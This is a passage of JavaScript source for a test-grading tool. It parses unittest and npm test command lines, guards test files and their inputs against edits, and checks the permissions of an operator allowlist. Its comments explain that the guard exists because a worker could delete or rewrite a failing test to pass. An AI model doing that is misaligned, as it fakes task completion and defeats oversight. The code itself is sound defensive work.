    }
    if (stop) { out.push(...args.slice(k + 1)); return out; }
  }
  return out;
}

/**
 * The paths `python -m unittest ARGS` loads, as words for SOURCE 2.
 *
 * unittest's command line is not a list of test paths. `discover` (unittest
 * compares `argv[1].lower()`, so `DISCOVER` and `Discover` are it too) takes a
 * START directory (`-s`, or the first positional; default `.`), a basename
 * PATTERN (`-p`, or the second; default `test*.py`) and a TOP-LEVEL directory
 * (`-t`, or the third) that is only where imports are rooted — it selects no
 * file, so it is not a word here. Read whole, `-t .` named the repository root
 * as a test directory and refused morning's own vocabulary command
 * (`VERIFIERS.unittest`). What discovery loads is the START directory
 * (guarded as a named directory: every file in it must be a test, or the bar
 * is refused) and every file under it matching the PATTERN (guarded as a
 * glob, so a test module ADDED there is seen). A start of `.` is the default
 * and adds only the glob. Without `discover`, positionals are test names: a
 * path is a word as written, and a dotted name is mapped to the module file or
 * package directory it imports.
 *
 * The command line is read the way argparse reads it, because every gap
 * between this reading and Python's is a file the command runs and the guard
 * does not cover (each was measured against python3 3.9.6):
 *   - a long option may be any unique prefix: `--start=src` is
 *     `--start-directory=src`;
 *   - `-s=src` is `-s src`, and short options cluster: `-qssrc`;
 *   - the flag and the positional set ONE value and the later word wins —
 *     `discover -s tests src` starts at `src`. Which is later depends on how
 *     argparse interleaves positionals, so a value given both ways is
 *     refused rather than guessed;
 *   - a start that is not a directory is IMPORTED as a module name
 *     (`-s pkg.checks` runs pkg/checks/*), so a start that is not a directory
 *     in the repository at base is refused.
 * An option this reading does not know, a value beginning with `=` (argparse
 * versions differ on a clustered `-qs=src`), and `-h` (which exits 0 having
 * run no test) are refused too.
 *
 * @returns {{words: string[]}|{refused: string}}
 */
function unittestWords(args, tracked) {
  const discover = typeof args[0] === "string" && args[0].toLowerCase() === "discover";
  const rest = discover ? args.slice(1) : args;
  const shown = (w) => String(w).slice(0, 60);
  const refuse = (why) => ({ refused: `the test command runs \`python -m unittest\` with ${why}` });
  // [long name, dest or null for a flag that takes no value]
  const LONG = [["--verbose", null], ["--quiet", null], ["--locals", null], ["--failfast", null], ["--catch", null], ["--buffer", null], ["--durations", "d"]];
  const SHORT = new Map([["v", null], ["q", null], ["f", null], ["c", null], ["b", null], ["k", "k"]]);
  if (discover) {
    LONG.push(["--start-directory", "s"], ["--pattern", "p"], ["--top-level-directory", "t"]);
    SHORT.set("s", "s").set("p", "p").set("t", "t");
  }
  const flag = { s: null, p: null, t: null };
  const pos = [];
  const NEGATIVE = /^-\d+$|^-\d*\.\d+$/;
  let onlyPositional = false;
  for (let k = 0; k < rest.length; k += 1) {
    const a = rest[k];
    if (onlyPositional || !a.startsWith("-") || a === "-" || NEGATIVE.test(a)) { pos.push(a); continue; }
    if (a === "--") { onlyPositional = true; continue; }
    let dest;
    let value;
    let option = a;
    if (a.startsWith("--")) {
      const eq = a.indexOf("=");
      const name = eq > 0 ? a.slice(0, eq) : a;
      if (name === "--help") return refuse("`--help`, which exits 0 having run no test");
      const exact = LONG.filter(([n]) => n === name);
      const hits = exact.length ? exact : LONG.filter(([n]) => n.startsWith(name));
      if (hits.length !== 1) {
        return refuse(`the option \`${shown(name)}\`, which ${hits.length ? "abbreviates more than one of its options" : "this machine does not read"}, so it cannot show which files the run loads`);
      }
      [option, dest] = hits[0];
      if (dest === null) {
        if (eq > 0) return refuse(`a value on \`${shown(a)}\`, a flag that takes none`);
        continue;
      }
      value = eq > 0 ? a.slice(eq + 1) : rest[++k];
    } else {
      const eq = a.indexOf("=");
      if (eq === 2 && SHORT.get(a[1])) {
        // `-s=src`: argparse splits an exact option string at `=`.
        dest = SHORT.get(a[1]);
        option = a.slice(0, 2);
        value = a.slice(3);
      } else {
        for (let c = 1; c < a.length; c += 1) {
          const ch = a[c];
          if (ch === "h") return refuse("`-h`, which exits 0 having run no test");
          if (!SHORT.has(ch)) return refuse(`the option \`-${shown(ch)}\` (in \`${shown(a)}\`), which this machine does not read, so it cannot show which files the run loads`);
          if (SHORT.get(ch) === null) continue;
          dest = SHORT.get(ch);
          option = `-${ch}`;
          value = c + 1 < a.length ? a.slice(c + 1) : rest[++k];
          break;
        }
        if (dest === undefined) continue;
      }
    }
    if (value === undefined || (value.startsWith("-") && !NEGATIVE.test(value))) return refuse(`\`${option}\` and no value after it`);
    if (value.startsWith("=")) return refuse(`\`${shown(a)}\`, whose value begins with \`=\` — Python versions read that differently, so this machine cannot show which value unittest uses`);
    if (dest in flag) flag[dest] = value;
  }
  const words = [];
  if (discover || !pos.length) {
    // The positional start / pattern / top fill in that order.
    const names = { s: "start directory", p: "pattern", t: "top-level directory" };
    const value = {};
    ["s", "p", "t"].forEach((d, n) => {
      const p = discover ? pos[n] : undefined;
      if (flag[d] !== null && p !== undefined) value.conflict = value.conflict || d;
      value[d] = flag[d] ?? p;
    });
    if (value.conflict) {
      const d = value.conflict;
      return refuse(`its ${names[d]} given twice, as \`-${d} ${shown(flag[d])}\` and as the word \`${shown(pos[["s", "p", "t"].indexOf(d)])}\`; unittest keeps whichever argparse reads last, so this machine cannot show which files the run loads`);
    }
    if (discover && pos.length > 3) return refuse(`${pos.length} positional words after \`discover\`, more than its start / pattern / top`);
    const start = value.s ?? ".";
    const pattern = value.p ?? "test*.py";
    const r = repoRelative(start);
    if (r === null) return { refused: `the test command starts unittest discovery at \`${shown(start)}\`, outside the repository, so this machine cannot show which files it loads` };
    if (r !== ".") {
      if (![...tracked].some((f) => f.startsWith(`${r}/`))) {
        return { refused: `the test command starts unittest discovery at \`${shown(start)}\`, which is not a directory in the repository at base; unittest would import it as a module name (\`pkg.checks\` runs pkg/checks/), and this machine does not follow that import` };
      }
      words.push(r);
    }
    // unittest matches the pattern against a file's basename; one with a slash matches nothing.
    if (!pattern.includes("/")) words.push(`${r === "." ? "" : `${r}/`}**/${pattern}`);
    return { words };
  }
  for (const name of pos) {
    if (PATH_LIKE.test(name) && (name.includes("/") || name.endsWith(".py"))) { words.push(name); continue; }
    const parts = name.split(".").filter(Boolean);
    let hit = null;
    for (let n = parts.length; n >= 1 && !hit; n -= 1) {
      const cand = parts.slice(0, n).join("/");
      if (tracked.has(`${cand}.py`)) hit = `${cand}.py`;
      else if ([...tracked].some((f) => f.startsWith(`${cand}/`))) hit = cand;
    }
    // A module absent at base is guarded as the file the mission would add.
    words.push(hit ?? `${parts.join("/")}.py`);
  }
  return { words };
}

/**
 * The files the `repo-tests` guard covers in `repo`, built so that the files
 * the declared test command loads — and the files that decide which of them
 * load, how they compile and what they read — are inside it, or the reason
 * this machine cannot show that.
 *
 *   1. names     `TEST_FILE_PATHSPECS`.
 *   2. the command itself: every tracked file or glob the scripts `npm test`
 *                executes name (following `npm run X` and `pre`/`post`), and
 *                the `jest` / `mocha` / `ava` file selections in package.json.
 *                A named DIRECTORY holding a file sources 1 and 3 do not reach
 *                is refused: this machine cannot tell which of its files the
 *                runner loads. A program it does not know is refused for the
 *                same reason, and so is a command that reaches NO test runner
 *                at all (`echo ok`, `tsc`): a PASS would grade nothing. A
 *                named directory, glob, or path not tracked at base is guarded
 *                as a pathspec too, so a file ADDED there is a FAIL.
 *   3. content   `TEST_CONTENT_MARKERS`, over tracked source files.
 *   4. runners   a named JS file that is not itself a test (it imports no test
 *                library) is a runner program: each module it loads by a
 *                literal relative name must already be guarded, and one it
 *                loads by a computed name is refused. A module preloaded by
 *                a flag (`--require`, `--import`, `-r`) is not a program
 *                but setup: source 5 guards and follows it.
 *   5. inputs    `TEST_INPUT_PATHSPECS` (package.json whole, lockfiles, every
 *                known runner config by name, compile config, test data
 *                directories), plus `PYTHON_TEST_INPUT_PATHSPECS` when the
 *                command reaches pytest or python; everything a config file
 *                or a package.json runner key LOADS (`configClosure`: module
 *                settings, literal imports and requires followed to their
 *                end, a workspace package's directory, a loaded path absent
 *                at base, non-code files named by a literal path and any
 *                literal path absent at base — and a computed load refuses
 *                the bar). The configs and modules the command line names by
 *                a `CONFIG_FLAGS` flag are followed the same way, and so is a
 *                runner program, up to the test files it loads. And the
 *                tracked non-code files a test names by a literal path (its
 *                data).
 *
 * @returns {{paths: string[], files: string[], tests: string[], named: string[]}|{error: string}|{refused: string}}
 */
export function repoTestsGuardPlan(repo, pkg = readPackage(repo)) {
  const all = gitListing(repo, ["ls-files", "-z"]);
  if (all.error) return { error: all.error };
  const tracked = new Set(all.files);
  const byName = trackedTestFiles(repo);
  if (byName.error) return { error: byName.error };
  const byContent = gitListing(repo, ["grep", "-l", "-z", "-I", "-E", ...TEST_CONTENT_MARKERS.flatMap((p) => ["-e", p]), "--", ...SOURCE_PATHSPECS]);
  if (byContent.error) return { error: byContent.error };
  const nameSet = new Set(byName.files);
  const contentSet = new Set(byContent.files);
  const guarded = new Set([...nameSet, ...contentSet]);

  const scripts = (pkg && typeof pkg.scripts === "object" && pkg.scripts) || {};
  const chain = testScriptChain(scripts);
  if (chain.refused) return guardRefusal(chain.refused);

  // SOURCE 2: the words the command and the runner config name.
  const words = [];
  const programs = new Set();
  /** Tracked files the command names by a config or module flag (`CONFIG_FLAGS`): followed like any config. */
  const flagSeeds = new Set();
  const flagSpecs = new Set();
  /** Environment files the command loads without naming them (`dotenv`'s `./.env`). */
  const envSpecs = new Set();
  /**
   * The configs and modules `args` name by a flag `prog` reads as naming one:
   * followed like any config file (`configClosure`), not merely guarded as
   * files; one base does not hold is guarded as the path a loader would try.
   */
  const readFlags = (args, prog) => {
    for (let k = 0; k < args.length; k += 1) {
      const a = args[k];
      const flag = a.startsWith("--") ? a.split("=")[0] : a;
      if (!(CONFIG_FLAGS.has(flag) || SHORT_CONFIG_FLAGS.get(flag)?.has(prog))) continue;
      const value = a.startsWith("--") && a.includes("=") ? a.slice(a.indexOf("=") + 1) : args[++k];
      if (!value || value.startsWith("-")) continue;
      if (DOTENV_PRELOAD.test(value)) envSpecs.add(`:(literal)${DOT_ENV}`);
      // `--import ./setup.js?v=1` loads `./setup.js`: the loader drops a query or hash.
      for (const v of new Set([value, dropQueryHash(value)])) {
        if (!v) continue;
        const hit = trackedTarget(v, "", tracked);
        if (hit) { flagSeeds.add(hit); continue; }
        const r = repoRelative(v);
        if (r && r !== "." && (PATH_LIKE.test(r) || /^\.{1,2}\//.test(v))) {
          for (const c of [r, `${r}.js`, `${r}.mjs`, `${r}.cjs`, `${r}.ts`, `${r}.mts`, `${r}.cts`, `${r}.json`]) flagSpecs.add(`:(literal)${c}`);
        }
      }
    }
  };
  const ran = [];
  /** Does every runner the command starts load each test file on its own (see `ISOLATING_RUNNERS`)? */
  let isolating = true;
  let python = false;
  const isAssignment = (w) => /^[A-Za-z_][A-Za-z0-9_]*=/.test(w);
  for (const seg of chain.segments) {
    // NODE_OPTIONS set by an assignment in the segment — before the program,
    // or after `cross-env` — is read by every node process the segment
    // starts, whatever program it runs: its preloads are node's own flags.
    readFlags(seg.filter((w) => w.startsWith("NODE_OPTIONS=")).flatMap((w) => w.slice("NODE_OPTIONS=".length).split(/\s+/).filter(Boolean)), "node");
    let plain = seg.filter((w) => !isAssignment(w));
    let i = 0;
    for (;;) {
      if (WRAPPERS.has(plain[i])) {
        // The `dotenv` wrapper (dotenv-cli) loads `./.env` into the program it runs.
        if (plain[i] === "dotenv") envSpecs.add(`:(literal)${DOT_ENV}`);
        i += 1;
        while (i < plain.length && (plain[i].startsWith("-") || isAssignment(plain[i]))) i += 1;
        continue;
      }
      if (SCRIPT_RUNNERS.has(plain[i])) {
        let j = i + 1;
        if (["run", "run-script", "test", "t"].includes(plain[j]) || typeof scripts[plain[j]] === "string") { i = plain.length; break; }
        if (["exec", "dlx", "x"].includes(plain[j])) j += 1;
        i = j;
        continue;
      }
      break;
    }
    const prog = plain[i];
    if (prog === undefined || RUN_ALL.has(prog) || INERT_PROGRAMS.has(prog)) continue;
    const progRel = repoRelative(prog);
    const progIsJsFile = Boolean(progRel && tracked.has(progRel) && JS_PROGRAM.test(progRel));
    if (!TEST_LAUNCHERS.has(prog) && !progIsJsFile) {
      return guardRefusal(`the test command runs \`${prog.slice(0, 60)}\`, and this machine cannot show which files that program loads`);
    }
    ran.push(prog);
    if (!runnerIsolatesFiles(prog, plain.slice(i + 1))) isolating = false;
    if (["pytest", "python", "python3"].includes(prog)) python = true;
    /** Index in `plain` of the word after `-m unittest`, when this segment runs unittest. */
    let unittestAt = -1;
    if (prog === "python" || prog === "python3") {
      plain = [...plain.slice(0, i + 1), ...splitPythonArgs(plain.slice(i + 1))];
      for (let k = i + 1; k < plain.length; k += 1) {
        const w = plain[k];
        if (w === "-m") { if (plain[k + 1] === "unittest") unittestAt = k + 2; break; }
        if (w === "-c" || !w.startsWith("-") || w === "--") break;
        if (w === "-W" || w === "-X") k += 1;
      }
    }
    // The configs and modules this segment names by a flag are followed like
    // any config file (`configClosure`), not merely guarded as files.
    readFlags(plain.slice(i + 1), prog);
    for (const w of plain.slice(i, unittestAt >= 0 ? unittestAt : plain.length)) {
      const eq = w.indexOf("=");
      words.push(eq > 0 ? w.slice(eq + 1) : w);
    }
    if (unittestAt >= 0) {
      const ut = unittestWords(plain.slice(unittestAt), tracked);
      if (ut.refused) return guardRefusal(ut.refused);
      words.push(...ut.words);
    }
    // Which named files does this segment EXECUTE as a program, rather than
    // hand to a test runner as a test? Only those are SOURCE 4's business: a
    // test file's own imports are the code under test.
    if (progIsJsFile) { programs.add(progRel); continue; }
    if (!SCRIPT_LAUNCHERS.has(prog)) continue;
    const args = plain.slice(i + 1);
    let testMode = false;
    for (let k = 0; k < args.length; k += 1) {
      const a = args[k];
      const flag = a.split("=")[0];
      if (INLINE_FLAGS.has(flag)) {
        return guardRefusal(`the test command runs \`${prog} ${flag}\`, inline code whose loads this machine cannot read`);
      }
      if (flag === "--test") { testMode = true; continue; }
      if (flag === "-m") {
        if (!["pytest", "unittest"].includes(args[k + 1])) {
          return guardRefusal(`the test command runs \`${prog} -m ${String(args[k + 1] ?? "").slice(0, 40)}\`, a module whose loads this machine cannot read`);
        }
        testMode = true;
        k += 1;
        // Everything after `-m unittest` is unittest's command line, read by `unittestWords`.
        if (args[k] === "unittest") break;
        continue;
      }
      if (PRELOAD_FLAGS.has(flag)) {
        // A preloaded module is setup, not a program that picks tests: it is
        // in `flagSeeds` above and `configClosure` guards and follows it.
        if (!a.includes("=")) k += 1;
        continue;
      }
      if (a.startsWith("-")) continue;
      if (k === 0 && a === "test" && (prog === "bun" || prog === "deno")) { testMode = true; continue; }
      if (!testMode) {
        const r = repoRelative(a);
        if (r && tracked.has(r)) programs.add(r);
        break;
      }
    }
  }
  if (!ran.length) {
    const what = chain.segments.map((s) => s.filter((w) => !isAssignment(w))[0]).filter(Boolean);
    return guardRefusal(`the test command runs no test runner this machine knows${what.length ? ` (it runs only ${[...new Set(what)].slice(0, 4).map((w) => `\`${w.slice(0, 30)}\``).join(", ")})` : ""}, `
      + "so a PASS would grade no test at all");
  }
  const config = {};
  for (const key of RUNNER_CONFIG_KEYS) if (pkg && pkg[key] !== undefined) config[key] = pkg[key];
  if (config.jest && typeof config.jest === "object") {
    if (config.jest.testRegex !== undefined) {
      return guardRefusal("package.json jest.testRegex selects the test files by a regular expression this machine cannot map to files");
    }
    for (const g of [].concat(config.jest.testMatch || [], config.jest.roots || [])) words.push(String(g));
  }
  if (config.mocha && typeof config.mocha === "object") for (const g of [].concat(config.mocha.spec || [])) words.push(String(g));
  if (config.ava && typeof config.ava === "object") for (const g of [].concat(config.ava.files || [])) words.push(String(g));

  const named = new Set();
  /** Pathspecs for what the command names that a tracked-file list cannot hold: globs, directories, paths absent at base. */
  const namedSpecs = new Set();
  /** The paths the command names that are absent at base: a file created there is one the mission chose to run. */
  const absentNamed = new Set();
  for (const raw of words) {
    if (raw.startsWith("-")) continue;
    const rel = repoRelative(raw);
    if (!rel) continue;
    if (/[*?[\]{}]/.test(rel)) {
      for (const pattern of expandBraces(rel)) {
        const hit = gitListing(repo, ["ls-files", "-z", "--", `:(glob)${pattern}`]);
        if (hit.error) return { error: hit.error };
        for (const f of hit.files) named.add(f);
        namedSpecs.add(`:(glob)${pattern}`);
      }
      continue;
    }
    if (tracked.has(rel)) { named.add(rel); continue; }
    const prefix = rel === "." ? "" : `${rel}/`;
    const inside = all.files.filter((f) => f.startsWith(prefix));
    if (!inside.length) {
      // Not in the repository at base. Guarded as a path all the same: a file
      // the command names that the mission CREATES is a file it chose to run.
      if (rel !== "." && PATH_LIKE.test(rel)) { namedSpecs.add(`:(literal)${rel}`); absentNamed.add(`:(literal)${rel}`); }
      continue;
    }
    const loose = inside.filter((f) => !guarded.has(f));
    if (loose.length) {
      return guardRefusal(`the test command names the directory \`${rel}\`, which holds ${loose.length} file${loose.length === 1 ? "" : "s"} `
        + `(${loose.slice(0, 2).join(", ")}) this machine does not recognise as tests, so it cannot show which of them the runner loads`);
    }
    // Every file in it is already a test; guard the directory itself so a file ADDED there is seen.
    if (rel !== ".") namedSpecs.add(`:(literal)${rel}`);
  }
  for (const f of named) guarded.add(f);

  // SOURCE 4: a runner program's own loads.
  for (const f of programs) {
    guarded.add(f);
    if (contentSet.has(f)) continue;
    if (!JS_PROGRAM.test(f)) {
      if (OPAQUE_PROGRAM.test(f)) {
        return guardRefusal(`the test command runs \`${f}\`, a program whose loads this machine cannot read, so it cannot show which files it runs`);
      }
      continue;
    }
    const { loads, computed } = runnerImports(repo, f, tracked);
    if (computed) {
      return guardRefusal(`the test command runs \`${f}\`, which loads modules by a computed name, so this machine cannot show which files it runs`);
    }
    const loose = loads.filter((l) => !guarded.has(l));
    if (loose.length) {
      return guardRefusal(`the test command runs \`${f}\`, which loads \`${loose[0]}\` — neither named nor written like a test, `
        + "so this machine cannot tell whether it is a test or the code under test");
    }
  }
  const tests = [...guarded].sort();

  // SOURCE 5: the run's inputs that are not tests.
  const inputSpecs = [...TEST_INPUT_PATHSPECS, ...(python ? PYTHON_TEST_INPUT_PATHSPECS : [])];
  const inputs = gitListing(repo, ["ls-files", "-z", "--", ...inputSpecs]);
  if (inputs.error) return { error: inputs.error };
  const inputSet = new Set(inputs.files);
  const modules = new Set();
  const seeds = inputs.files.filter((f) => CONFIG_FILE.test(f));
  for (const key of RUNNER_CONFIG_KEYS) {
    for (const tok of packageRunnerModules(config[key])) {
      const hit = trackedTarget(tok, "", tracked);
      if (hit) { modules.add(hit); seeds.push(hit); }
    }
  }
  for (const f of flagSeeds) { modules.add(f); seeds.push(f); }
  // A runner PROGRAM the command executes is followed too, but stops at a file
  // the run loads as a test: what a test imports is the code under test.
  const programSeeds = [...programs].filter((f) => JS_PROGRAM.test(f) && !flagSeeds.has(f));
  const stop = new Set(tests.filter((f) => !programs.has(f) && !flagSeeds.has(f)));
  const closure = configClosure(repo, seeds, tracked, workspacePackages(repo, tracked), { programs: programSeeds, stop, dirs: trackedDirs(tracked) });
  if (closure.refused) return closure;
  for (const m of closure.files) modules.add(m);
  for (const f of tests) {
    if (!/\.((m|c)?(j|t)sx?|py)$/.test(f)) continue;
    for (const d of testDataFiles(repo, f, tracked)) modules.add(d);
  }
  const files = new Set([...guarded, ...inputSet, ...modules]);
  const extra = [...files].filter((f) => !nameSet.has(f) && !inputSet.has(f)).sort();
  const nonTestSpecs = [...new Set([...inputSpecs, ...absentNamed, ...flagSpecs, ...envSpecs, ...closure.specs, ...TEST_SETUP_PATHSPECS])].sort();
  return {
    paths: [...TEST_FILE_PATHSPECS, ...inputSpecs, ...[...new Set([...namedSpecs, ...flagSpecs, ...envSpecs, ...closure.specs])].sort(), ...extra.map((f) => `:(literal)${f}`)],
    files: [...files].sort(),
    tests,
    named: extra,
    // A NEW test file is not an edit to the old ones — but only where the
    // runner loads each test file in its own process or module registry, so
    // an added file cannot reach into the run of an existing one. Everything
    // that is an input of the run rather than a test stays excluded, so adding
    // a config, a setup module, fixture data, or the very file the command
    // names but base lacks is still a FAIL.
    allowAdded: isolating ? [...TEST_FILE_PATHSPECS, ...nonTestSpecs.map(excludeSpec)] : null,
  };
}

/**
 * The runners that load every test file in isolation: `node --test` runs each
 * file in its own child process (unless test isolation is switched off), jest
 * gives each file its own module registry and global context, and ava runs
 * each file in its own worker. mocha, tape, jasmine, pytest, unittest, vitest
 * (whose `isolate` can be turned off from a config this machine does not
 * evaluate) and a runner program share one process across files: an added
 * file there can patch what an existing test sees, so no addition is allowed.
 */
export const ISOLATING_RUNNERS = Object.freeze(["node --test", "jest", "ava"]);

function runnerIsolatesFiles(prog, args) {
  if (prog === "jest" || prog === "ava") return true;
  if (prog === "node") {
    if (!args.includes("--test")) return false;
    return !args.some((a) => /^--(experimental-)?test-isolation(=|$)/.test(a) && !/=process$/.test(a));
  }
  return false;
}

/** Setup and shared-fixture files a runner loads beside the tests. Adding one is never an added test. */
const TEST_SETUP_PATHSPECS = Object.freeze([
  ":(glob)**/conftest.py",
  ":(glob)**/setup.*",
  ":(glob)**/*setup*.*",
  ":(glob)**/*Setup*.*",
  ":(glob)**/*teardown*.*",
  ":(glob)**/*.config.*",
  ":(glob)**/*rc",
  ":(glob)**/*rc.*",
]);

/** `:(glob)x` → `:(exclude,glob)x`, `:(literal)x` → `:(exclude,literal)x`, a bare path → `:(exclude,literal)x`. */
function excludeSpec(spec) {
  const m = /^:\(([^)]*)\)(.*)$/s.exec(spec);
  if (m) return `:(exclude,${m[1]})${m[2]}`;
  return `:(exclude,literal)${spec}`;
}

function repoTestsRefusal(why, missing, todo) {
  return {
    ok: false,
    error: `typed done_when refused: repo-tests: ${why}`,
    blocked: { missing, why, do: todo },
  };
}

/**
 * Resolve `{"verifier":"repo-tests"}` against the repository it will grade.
 *
 * @param {{verifier: "repo-tests"}} typed  already validated
 * @param {{repo?: string|null, carriesGuard?: boolean}} opts
 */
export function resolveRepoTestsBar(typed, { repo = null, carriesGuard = false } = {}) {
  if (!carriesGuard) {
    return repoTestsRefusal(
      "this bar is the repository's tests AND a guard that the mission did not edit them, "
        + "and this caller cannot write the guard into the contract — running the test command without it "
        + "would let a worker delete or rewrite a failing test to go green",
      "a contract that can carry the repo-tests guard",
      "Re-queue it as a single mission (not a fleet stream or fleet parent), which writes both halves into one contract.",
    );
  }
  if (!repo) {
    return repoTestsRefusal(
      "no repository was named, so there is no declared test command to read",
      "the repository this bar grades",
      "Claim the mission from a machine with the repository checked out.",
    );
  }
  const declared = declaredTestCommand(repo);
  if (declared.missing) {
    return repoTestsRefusal(
      declared.missing,
      "a test command the repository declares",
      "Add a real scripts.test to package.json and commit it, or state a different bar.",
    );
  }
  const plan = repoTestsGuardPlan(repo);
  if (plan.error) {
    return repoTestsRefusal(
      `the repository's test files could not be listed (${plan.error}), so the guard over them could not be measured`,
      "a listing of the repository's test files",
      `Check that ${repo} is a git repository this account can read, then re-queue.`,
    );
  }
  if (plan.refused) {
    return repoTestsRefusal(
      plan.refused,
      "a test command whose files this machine can show are guarded",
      "Name the test files in scripts.test, or keep them under test/, tests/, __tests__/ or spec/ or as *.test.* / *.spec.* files, "
        + "or state a different bar.",
    );
  }
  if (!plan.tests.length) {
    return repoTestsRefusal(
      "no tracked file is a test this machine can recognise — by name, by content, or by the test command naming it — "
        + "so the guard would compare an empty set and could never fail",
      "test files this machine can recognise and guard",
      "Commit the tests under test/, tests/, __tests__/ or spec/, or as *.test.* / *.spec.* files, or state a different bar.",
    );
  }
  return {
    ok: true,
    // This machine's text. The wire supplied a name and nothing else.
    doneWhen: declared.command,
    provenance: "remote",
    source: "typed",
    verifier: typed.verifier,
    typed: { verifier: typed.verifier },
    invariants: [{
      id: REPO_TESTS_GUARD_ID,
      assert: "no_changes_under",
      paths: plan.paths,
      ...(plan.allowAdded ? { allow_added: plan.allowAdded } : {}),
      from: "typed done_when repo-tests",
    }],
    guardedFiles: plan.files.length,
    passLabel: REPO_TESTS_PASS_LABEL,
  };
}

/**
 * Does `raw` name a vocabulary verifier — by id (`npm-test`) or by the exact
 * text of the command it runs (`npm test`)? The SAME lookup
 * `resolveClaimedDoneWhen` uses (same `ALIASES` map, same `normalise`),
 * exposed standalone for a caller that is not gating network arrival — a
 * LOCAL, operator-typed `--done-when` never passes through
 * `resolveClaimedDoneWhen` (that function only runs when `provenance !==
 * "local"`), but still has to decide, before telling the cloud anything,
 * whether what it is about to send is a name the cloud's own closed
 * vocabulary (`sessiontwin/supabase/functions/_shared/done-when.ts`) will
 * accept or a bespoke shell predicate the cloud's 400 refuses by design. A
 * SECOND lookup with its own copy of the rule would be exactly the drift this
 * file's header warns about — one implementation, reused.
 *
 * @param {string|null|undefined} raw
 * @returns {boolean}
 */
export function isVocabularyDoneWhen(raw) {
  const text = typeof raw === "string" ? raw.trim() : "";
  if (!text) return false;
  return ALIASES.has(normalise(text));
}

/**
 * The command text THIS machine runs for a vocabulary spelling — `npm test`
 * for `npm-test`, `npm run test` or `npm test` — or null when `raw` names no
 * verifier. The same `ALIASES` lookup as `isVocabularyDoneWhen`, returning the
 * table's own text: a caller carrying a command forward out of a file it did
 * not write (`lib/repo-tests.js`, reading a repository's previous
 * `contract.json`) carries this machine's words, never the file's.
 *
 * @param {string|null|undefined} raw
 * @returns {string|null}
 */
export function vocabularyCommand(raw) {
  const text = typeof raw === "string" ? raw.trim() : "";
  if (!text) return null;
  const id = ALIASES.get(normalise(text));
  return id ? VERIFIERS[id] : null;
}

export function allowedCommandsPath(home = homedir()) {
  return join(morningHome({ home }), "allowed-commands");
}

export function allowedCommandsDir(home = homedir()) {
  return morningHome({ home });
}

/**
 * Is this path something only THIS account controls?
 *
 * The mode check on the file alone is a check that stops being a check (rule
 * 11). Two inputs defeat it while leaving it green:
 *
 *   the containing directory   a `~/.morning` any other account may write is a
 *                              directory in which another account can unlink
 *                              `allowed-commands` and create its own — owned by
 *                              them, mode 0600, and therefore *passing* the
 *                              file check verbatim. Guarding the file's
 *                              permissions inside a directory anyone can
 *                              replace it in guards nothing.
 *   the owner                  nothing ever compared `st.uid` to ours. A file
 *                              planted by another account, or reached through a
 *                              symlink into a directory they own, is 0600 —
 *                              just not 0600 *for us*.
 *
 * Both arrive at the same place: a string this machine's operator never wrote
 * becomes the one `done_when` that bypasses the vocabulary and reaches
 * `spawnSync(…, {shell: true})` as the founder's UID. That is exactly the edge
 * this file exists to close, re-opened one level up from where it was closed.
 *
 * A refusal you cannot act on is a dead end (rule 7), so each answer carries the
 * command that clears it — and the command differs per reason, which is why the
 * remedy is decided here rather than assumed by the caller.
 *
 * @returns {{why: string, do: string}|null} why it is not trustworthy, or null
 */
/* `insecureReason` lives in lib/fs-trust.js since 2026-11-13 (SEC-30): the
 * credential store applies the same check to its directory. One copy. */

/**
 * Read the operator's allowlist.
 *
 * Refuses a file any other account can write to. An allowlist that the whole
 * machine may edit is not an operator decision, and honouring it would turn a
 * group-writable home directory into the very remote-execution edge this file
 * exists to close. A refusal here reports `insecure`, never an empty list —
 * "the file said nothing" and "the file could not be trusted" must not read
 * alike (R11: a failed measurement must not print as a clean one).
 *
 * "Trustworthy" is the file, its OWNER, and the directory holding it — see
 * `insecureReason`. Checking only the file's mode is the same check with two of
 * its three inputs removed.
 *
 * @returns {{ok: boolean, commands: Set<string>, path: string, insecure?: string, remedy?: string}}
 */
export function readAllowedCommands(home = homedir()) {
  const path = allowedCommandsPath(home);
  const empty = { ok: true, commands: new Set(), path };
  if (!existsSync(path)) return empty;

  // The directory FIRST: a file's own mode says nothing when anyone may swap
  // the file out from under it.
  const bad = insecureReason(allowedCommandsDir(home), "directory")
    || insecureReason(path, "file");
  if (bad) {
    return { ok: false, commands: new Set(), path, insecure: bad.why, remedy: bad.do };
  }

  let body;
  try {
    body = readFileSync(path, "utf8");
  } catch (err) {
    return { ok: false, commands: new Set(), path, insecure: `cannot read ${path}: ${err.message}` };
  }

  const commands = new Set();
  for (const line of body.split("\n")) {
    const t = line.trim();
    if (!t || t.startsWith("#")) continue;
    commands.add(t);
  }
  return { ok: true, commands, path };
}

/**
 * Add one command to the operator's allowlist.
 *
 * The way out of a refusal has to be a command, not a paragraph — a refusal you
 * cannot act on is a dead end, and "open this file and add a line, and get the
 * permissions right" is a paragraph. This is deliberately the ONLY writer: it
 * is reached from `morning allow`, which a human types, and from nowhere that
 * a network response can influence.
 *
 * @returns {{ok: boolean, added?: boolean, path: string, error?: string}}
 */
export function allowCommand(command, { home = homedir() } = {}) {
  const text = String(command ?? "").trim();
  const path = allowedCommandsPath(home);
  if (!text) return { ok: false, path, error: "nothing to allow — pass the command verbatim" };
  if (text.includes("\n") || text.includes("\r")) {
    // One command per line is the file format; a multi-line "command" would
    // silently authorise more than the operator read out loud.
    return { ok: false, path, error: "a command containing a newline is more than one command" };
  }

  const existing = readAllowedCommands(home);
  if (!existing.ok) return { ok: false, path, error: existing.insecure };
  if (existing.commands.has(text)) return { ok: true, added: false, path };

  // `readAllowedCommands` only judges the directory once the FILE exists —
  // deliberately, because a machine with no `~/.morning` at all must fall
  // through to the vocabulary rather than refuse every mission. The writer has
  // no such excuse: writing the operator's one free-form authorisation into a
  // directory other accounts can edit would report success now and be refused
  // every night afterwards, which is the worst of both.
  const dir = allowedCommandsDir(home);
  if (existsSync(dir)) {
    const dirBad = insecureReason(dir, "directory");
    if (dirBad) return { ok: false, path, error: dirBad.why };
  }
  mkdirSync(dir, { recursive: true, mode: 0o700 });
  const prior = existsSync(path) ? readFileSync(path, "utf8") : "";
  const head = prior && !prior.endsWith("\n") ? `${prior}\n` : prior;
  writeFileSync(path, `${head}${text}\n`, { mode: 0o600 });
  try { chmodSync(path, 0o600); } catch { /* best effort — readAllowedCommands re-checks */ }
  return { ok: true, added: true, path };
}

/**
 * Decide what a claimed mission's `done_when` may become on this machine.
 *
 * @param {string|object|null|undefined} raw  exactly what the cloud sent — a
 *   verifier name, the exact text of one, or a typed object (see
 *   `TYPED_VERIFIERS`)
